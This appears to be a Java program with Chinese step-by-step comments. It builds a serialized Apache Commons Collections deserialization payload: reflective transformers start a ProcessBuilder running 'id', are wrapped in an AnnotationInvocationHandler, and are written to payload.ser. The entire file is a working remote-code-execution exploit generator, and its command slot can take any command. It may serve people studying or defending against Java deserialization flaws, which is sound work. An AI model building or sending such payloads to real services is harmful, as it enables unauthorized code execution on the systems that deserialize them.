import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.util.HashMap;
import java.util.Map;

public class PayloadBuilder {
    public static void main(String[] args) throws Exception {
        // 1. 组装 Transformer 链
        Transformer[] transformers = new Transformer[]{
                // 第一步：获取 ProcessBuilder.class
                new ConstantTransformer(ProcessBuilder.class),
                // 第二步：调用 getConstructor(String[].class) 获取构造方法
                new InvokerTransformer(
                        "getConstructor",
                        new Class[]{Class[].class},
                        new Object[]{new Class[]{String[].class}}
                ),
                // 第三步：调用 newInstance 创建 ProcessBuilder("id") 实例
                // new Object[]{new String[]{"id"}} 多包一层，防止 varargs 拆开 String[]
                new InvokerTransformer(
                        "newInstance",
                        new Class[]{Object[].class},
                        new Object[]{new Object[]{new String[]{"id"}}}
                ),
                // 第四步：调用 inheritIO() 让输出继承到终端
                new InvokerTransformer(
                        "inheritIO",
                        new Class[0],
                        new Object[0]
                ),
                // 第五步：调用 start() 启动进程执行命令
                new InvokerTransformer(
                        "start",
                        new Class[0],
                        new Object[0]
                )
        };
        Transformer chain = new ChainedTransformer(transformers);

        // 2. 把 ChainedTransformer 放入 TransformedMap
        Map innerMap = new HashMap();
        innerMap.put("value", "anything");
        Map transformedMap = TransformedMap.decorate(innerMap, null, chain);

        // 3. 用 AnnotationInvocationHandler 包装 TransformedMap
        // 反射获取 AnnotationInvocationHandler 类
        Class<?> clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor = clazz.getDeclaredConstructor(Class.class, Map.class);
        constructor.setAccessible(true);
        // 创建 AnnotationInvocationHandler 实例
        // 参数1：Target.class
        // 参数2：transformedMap —— 我们精心构造的、带有恶意 Transformer 的 Map
        Object handler = constructor.newInstance(Target.class, transformedMap);

        // 4. 序列化为 payload.ser
        try (ObjectOutputStream out = new ObjectOutputStream(
                new FileOutputStream("data/payload.ser"))) {
            out.writeObject(handler);
        }
        System.out.println("payload.ser 已生成");
    }
}